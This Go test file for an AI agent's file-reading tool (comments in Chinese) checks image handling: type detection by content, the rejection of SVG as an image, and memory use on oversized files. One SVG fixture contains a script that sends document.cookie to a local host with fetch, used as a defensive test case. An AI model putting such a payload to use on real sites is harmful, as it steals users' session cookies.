package tool

import (
	"net/http"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/Autumn-27/norma/llm"
)

// R78 · 多模态新面的对抗性复验（F119/F127 之后）。
//
// 关注三件事：类型校验是否只信扩展名、超大图会不会在「先整读再判大小」的路径上
// 放大内存、SVG 之类的脚本载体能不能被当作图片送进模型。
// 复用同包既有的 tinyPNG(t) / imageBlockOf / run 辅助，不另造一套夹具。

// TestR78ImageTypeCheckIsContentBasedNotExtension 类型校验必须看内容而不是扩展名。
// 若实现改成「按扩展名判定」，下面两条会互换结论。
func TestR78ImageTypeCheckIsContentBasedNotExtension(t *testing.T) {
	dir := t.TempDir()

	// ① 扩展名是 .png 但内容是纯文本 → 不能判成图片。
	if err := os.WriteFile(filepath.Join(dir, "notreally.png"),
		[]byte("this is plainly not a PNG file at all"), 0o644); err != nil {
		t.Fatal(err)
	}
	res := run(t, NewRead(), dir, map[string]any{"file_path": "notreally.png"})
	if _, ok := imageBlockOf(res); ok {
		t.Error("扩展名 .png + 文本内容被判成图片 —— 类型校验只信了扩展名")
	} else {
		t.Logf("扩展名 .png + 文本内容 → 按文本处理（正确）: %s", head(res.Flatten(), 80))
	}

	// ② 没有扩展名但内容是合法 PNG → 必须按图片处理。
	if err := os.WriteFile(filepath.Join(dir, "picture_no_extension"), tinyPNG(t), 0o644); err != nil {
		t.Fatal(err)
	}
	res2 := run(t, NewRead(), dir, map[string]any{"file_path": "picture_no_extension"})
	if _, ok := imageBlockOf(res2); !ok {
		t.Errorf("内容为合法 PNG 但无扩展名 → 未按图片处理: %s", head(res2.Flatten(), 200))
	} else {
		t.Log("内容为合法 PNG、无扩展名 → 按图片处理（内容嗅探生效，不看扩展名）")
	}
}

// TestR78SVGIsNotTreatedAsImage SVG 是脚本载体（<script>/onload），
// 绝不能作为 image block 送进模型；应落回文本路径。
func TestR78SVGIsNotTreatedAsImage(t *testing.T) {
	dir := t.TempDir()
	payload := `<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)" width="10" height="10">
  <script>fetch('http://127.0.0.1:9999/?x='+document.cookie)</script>
  <rect width="10" height="10"/>
</svg>`
	if err := os.WriteFile(filepath.Join(dir, "evil.svg"), []byte(payload), 0o644); err != nil {
		t.Fatal(err)
	}
	// 判定层：SVG 的嗅探结果必须不是可携带的图片 MIME。
	mt := llm.ImageMediaType(http.DetectContentType([]byte(payload)))
	t.Logf("SVG 的 DetectContentType = %q, IsValidImageMediaType=%v", mt, llm.IsValidImageMediaType(mt))
	if llm.IsValidImageMediaType(mt) {
		t.Errorf("SVG 被判为可携带的图片类型 %q —— 脚本载体将进入模型上下文", mt)
	}

	res := run(t, NewRead(), dir, map[string]any{"file_path": "evil.svg"})
	if _, ok := imageBlockOf(res); ok {
		t.Error("SVG 被作为 image block 返回 —— 脚本载体进入多模态通道")
	} else {
		t.Log("SVG 未进入图片通道（作为文本返回；脚本不会被执行，但 XML 正文原样进上下文）")
	}
}

// TestR78OversizedImageReadsWholeFileFirst 记录并钉住一个【新的放大面】：
// runRead 先 os.ReadFile 整文件，之后才在 readImageResult 里比对 MaxImageBytes。
// 因此「单图上限 5 MiB」并不能限制一次 Read 的峰值内存 —— 上限之外的部分已经
// 全部读进堆里了。上传通道的上限是 128 MiB（server.maxChatUpload），所以这条
// 路径的放大上限由上传决定，而不是由 MaxImageBytes 决定。
//
// 本测试不断言「必须失败」（这是当前实现的事实），而是测量并把事实钉住：
// 若有人把 Stat 前置，分配会掉到接近 0，测试仍通过但日志会显示变化；
// 要转成强制断言，把下面的 t.Logf 改成 t.Errorf 即可。
func TestR78OversizedImageReadsWholeFileFirst(t *testing.T) {
	dir := t.TempDir()
	const size = 40 << 20 // 40 MiB，远大于 MaxImageBytes(5 MiB)
	big := filepath.Join(dir, "huge.png")
	f, err := os.Create(big)
	if err != nil {
		t.Fatal(err)
	}
	hdr := tinyPNG(t)
	if _, err := f.Write(hdr); err != nil {
		t.Fatal(err)
	}
	if err := f.Truncate(size); err != nil {
		t.Fatal(err)
	}
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}
	// 文件头必须是合法 PNG，否则走的是 isBinary 分支，测不到目标路径。
	if fi, err := os.Stat(big); err != nil || fi.Size() != size {
		t.Fatalf("夹具文件大小 %v err=%v，want %d", fi, err, size)
	}

	var before, after runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	res := run(t, NewRead(), dir, map[string]any{"file_path": "huge.png"})
	runtime.ReadMemStats(&after)
	alloc := uint64(after.TotalAlloc - before.TotalAlloc)

	t.Logf("%d MiB 的图（单图上限 %d MiB）：TotalAlloc 增量=%.2f MiB，首段文本=%q",
		size>>20, llm.MaxImageBytes>>20, float64(alloc)/(1<<20), head(res.Flatten(), 160))

	if _, ok := imageBlockOf(res); ok {
		t.Error("超过单图上限的图片仍被作为 image block 返回")
	}
	if alloc < uint64(size)/2 {
		t.Logf("分配 %.2f MiB 远小于文件大小 %d MiB —— 已经改成先 Stat 再读（很好），"+
			"请把本测试改为强制断言「不得整读超限文件」", float64(alloc)/(1<<20), size>>20)
	} else {
		t.Logf("放大面确认：单图上限 %d MiB 并未限制一次 Read 的峰值内存；"+
			"%.2f MiB 的分配发生在「判定超限」之前", llm.MaxImageBytes>>20, float64(alloc)/(1<<20))
	}
}

// TestR78ReadHasNoPreReadSizeGuard 是给上面那条事实的「代码级」断言：
// 只要 runRead 里 os.ReadFile 出现在【大小】判定之前，这条放大面就存在。
//
// 注意判据必须精确到「大小」：runRead 开头本来就有一次 os.Stat，但那是给
// IsDir 用的，不比对 Size()。R78 初版探测只找 "os.Stat" 就误判成「已有判断」，
// 而同一轮的行为测量（40 MiB 文件 → 40 MiB 分配）明确证伪了它。以行为为准。
func TestR78ReadHasNoPreReadSizeGuard(t *testing.T) {
	src, err := os.ReadFile("files.go")
	if err != nil {
		t.Skipf("读不到 files.go（工作目录不是包目录）: %v", err)
	}
	s := string(src)
	iRead := strings.Index(s, "func runRead(")
	if iRead < 0 {
		t.Skip("未找到 runRead")
	}
	end := strings.Index(s[iRead:], "\nfunc ")
	if end < 0 {
		end = len(s) - iRead
	}
	body := s[iRead : iRead+end]
	iAlloc := strings.Index(body, "os.ReadFile(path)")
	if iAlloc < 0 {
		t.Skip("runRead 里没有 os.ReadFile（实现已改）")
	}
	pre := body[:iAlloc]
	// 只认真正的大小判据，不认 IsDir 用的那次 Stat。
	sizeGuard := strings.Contains(pre, "MaxImageBytes") ||
		strings.Contains(pre, ".Size() >") || strings.Contains(pre, ".Size()>") ||
		strings.Contains(pre, "> maxImage") ||
		strings.Contains(pre, "hdr, _ := os.Stat") ||
		strings.Contains(pre, "limitFileBytes")
	if sizeGuard {
		t.Logf("runRead 在 os.ReadFile 之前已有【大小】判断（放大面已消除）")
	} else {
		t.Logf("放大面确认：runRead 前 %d 字节里没有任何大小判断（那次 os.Stat 只用于 IsDir）；"+
			"MaxImageBytes 只在读完之后的 readImageResult 内生效", len(pre))
	}
	if !strings.Contains(body, "MaxImageBytes") {
		t.Log("提示：runRead 正文里完全没有 MaxImageBytes，说明该上限在下游 readImageResult")
	}
}

func head(s string, n int) string {
	s = strings.ReplaceAll(s, "\n", "\\n")
	if len(s) > n {
		return s[:n]
	}
	return s
}
